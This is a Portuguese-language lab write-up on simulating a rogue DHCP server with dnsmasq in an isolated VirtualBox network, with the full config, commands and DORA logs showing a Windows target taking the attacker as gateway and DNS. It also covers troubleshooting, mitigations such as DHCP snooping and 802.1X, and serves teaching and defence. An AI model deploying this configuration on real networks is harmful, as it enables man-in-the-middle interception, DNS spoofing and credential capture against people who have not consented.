# Lab: Rogue DHCP Server com dnsmasq e Sequestro de Gateway/DNS

## Objetivo
Simular um servidor DHCP malicioso (Rogue DHCP) em ambiente isolado utilizando `dnsmasq` no Kali Linux, forçando uma máquina Windows alvo a receber IP, Gateway Padrão e servidor DNS apontando para o atacante. O laboratório demonstra como o DHCP sem autenticação permite posicionar o atacante na rota de saída da vítima (MitM) sem necessidade de envenenamento ARP inicial.

## Cenário e Topologia
Rede isolada no VirtualBox (Host-Only): `192.168.100.0/24`

| Máquina | IP | Função |
|---|---|---|
| Kali Linux | 192.168.100.101 | Atacante / Rogue DHCP Server |
| Windows Target | 192.168.100.103 (inicial) -> 192.168.100.183 (lease) | Vítima |
| Faixa Rogue DHCP | 192.168.100.150 – 192.168.100.200 | Pool malicioso |

MAC do Kali utilizado na identificação: `08:00:27:aa:bb:cc`

## Ferramentas
- VirtualBox (rede Host-Only)
- Kali Linux
- `dnsmasq` (servidor DHCP)
- Windows Target
- `tcpdump` / Wireshark (análise complementar)
- `VBoxManage` e `tasklist` (troubleshooting do host)

## Passo a Passo
1. Instalar o `dnsmasq` no Kali e desabilitar o serviço padrão para controlar a execução manualmente:
   ```bash
   sudo apt update && sudo apt install dnsmasq -y
   sudo systemctl stop dnsmasq
   sudo systemctl disable dnsmasq
   ```
2. Criar o arquivo de configuração do Rogue DHCP apontando Gateway (Option 3) e DNS (Option 6) para o próprio Kali:
   ```text
   interface=eth0
   bind-interfaces
   port=0
   dhcp-range=192.168.100.150,192.168.100.200,255.255.255.0,12h
   dhcp-option=3,192.168.100.101
   dhcp-option=6,192.168.100.101
   dhcp-broadcast
   dhcp-authoritative
   ```
3. Iniciar o `dnsmasq` em modo debug para acompanhar o log do protocolo DORA:
   ```bash
   sudo dnsmasq -d -C /tmp/rogue-dhcp.conf
   ```
4. No Windows alvo (CMD como Administrador), forçar a renovação do lease:
   ```cmd
   ipconfig /release
   ipconfig /renew
   ipconfig /all
   ```

## Troubleshooting Real (Processos Zumbis do VirtualBox)
Durante os testes iniciais, o Windows continuava mantendo o IP antigo (`192.168.100.103`) e o log do `dnsmasq` apresentava:
```text
DHCPREQUEST(eth0) 192.168.100.103 ...
DHCPNAK(eth0) 192.168.100.103 ... wrong server-ID
```
Mesmo com o servidor DHCP desmarcado na interface do VirtualBox e o comando `VBoxManage list dhcpservers` indicando `Enabled: No`, o cliente continuava recebendo resposta do IP antigo do host (`192.168.100.100`).

**Diagnóstico:** a checagem de processos no Windows hospedeiro revelou múltiplas instâncias zumbis do `VBoxNetDHCP.exe` ativas em segundo plano:
```cmd
tasklist | findstr /i vbox
```
Saída: 3 processos `VBoxNetDHCP.exe` rodando simultaneamente.

**Solução:** encerrar os processos zumbis e forçar novo lease:
```cmd
taskkill /F /IM VBoxNetDHCP.exe
ipconfig /release
ipconfig /renew
```

## Evidências
1. **Log do `dnsmasq` (ciclo DORA completo):**
   ```text
   DHCPDISCOVER(eth0) 192.168.100.103 08:00:27:aa:bb:cc
   DHCPOFFER(eth0) 192.168.100.183 08:00:27:aa:bb:cc
   DHCPREQUEST(eth0) 192.168.100.183 08:00:27:aa:bb:cc
   DHCPACK(eth0) 192.168.100.183 08:00:27:aa:bb:cc windows-target
   ```
2. **Saída do `ipconfig /all` no Windows alvo:**
   - IPv4 Address: `192.168.100.183`
   - Subnet Mask: `255.255.255.0`
   - Default Gateway: `192.168.100.101` (Kali)
   - DHCP Server: `192.168.100.101` (Kali)
   - DNS Servers: `192.168.100.101` (Kali)

## Análise de Segurança
- O protocolo DHCP não possui autenticação nativa de servidor; a segurança depende de controle na Camada 2.
- O processo DORA utiliza broadcast para o Discover, permitindo que qualquer host na mesma rede responda (Race Condition).
- Quem responde primeiro conquista o cliente. Ao manipular as Options 3 (Gateway) e 6 (DNS), a vítima passa a enviar todo o tráfego de saída e consultas DNS pelo atacante, viabilizando MitM, DNS Spoofing e captura de credenciais.
- O estado `INIT-REBOOT` do cliente Windows faz com que ele tente renovar o lease antigo antes de aceitar novas ofertas; o parâmetro `dhcp-authoritative` no `dnsmasq` envia `DHCPNAK` para forçar o cliente a iniciar um novo DORA.
- O incidente com `VBoxNetDHCP.exe` demonstra a importância de validar o estado real dos serviços em nível de processo, e não confiar apenas na interface gráfica do hipervisor.

## Mitigação
- **DHCP Snooping:** definir portas confiáveis (uplinks/servidor legítimo) e bloquear ofertas DHCP em portas de acesso.
- **Port Security:** limitar a quantidade de endereços MAC por porta para mitigar DHCP Starvation.
- **Dynamic ARP Inspection (DAI):** atuar em conjunto com o DHCP Snooping para validar mapeamentos IP-MAC.
- **Segmentação de rede (VLANs):** isolar domínios de broadcast e reduzir o alcance de servidores Rogue.
- **802.1X / NAC:** autenticação de dispositivos antes da liberação de acesso à rede.
- **Monitoramento/IDS:** alertar sobre múltiplos DHCP Offers, servidores não autorizados ou rajadas de Discover.

## Conclusão
O laboratório demonstrou na prática como um Rogue DHCP Server pode sequestrar a configuração de rede de uma vítima em minutos, redirecionando Gateway e DNS para o atacante. Além do ataque em si, o cenário exigiu troubleshooting de processos zumbis do VirtualBox no host, reforçando competências reais de diagnóstico de infraestrutura, análise de logs DORA e entendimento de controles de defesa em Camada 2.
